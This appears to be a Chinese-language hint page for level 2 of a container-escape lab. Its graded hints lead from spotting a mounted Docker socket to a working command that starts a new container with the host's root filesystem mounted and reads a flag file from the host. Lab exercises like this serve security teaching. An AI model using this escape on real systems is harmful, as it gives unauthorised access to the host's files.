# 第 2 关 · 分级提示

<details>
<summary>提示 1 —— 容器里多了什么</summary>

看看这个容器里有没有 docker 客户端，以及那个套接字在不在：

```bash
which docker
ls -l /var/run/docker.sock
docker version        # 能连上吗？能连上 Server 端，就说明你在跟宿主机的 Docker 守护进程说话
```
</details>

<details>
<summary>提示 2 —— 你在指挥宿主机的 Docker</summary>

`docker ps` 列出来的，是**宿主机**上的容器，不只是你这个。既然你能让宿主机守护进程干活，你就能让它**起一个新容器**，并且在起的时候决定挂载什么。
</details>

<details>
<summary>提示 3 —— 起一个把宿主机 / 挂进去的新容器</summary>

```bash
docker run --rm -v /:/hostfs alpine cat /hostfs/opt/escape-lab/flags/02
```

这里的 `-v /:/hostfs` 指的是**宿主机**的 `/`（守护进程在宿主机上执行），所以直接就把宿主机根目录挂进了这个新容器。不需要 `--privileged`。
</details>
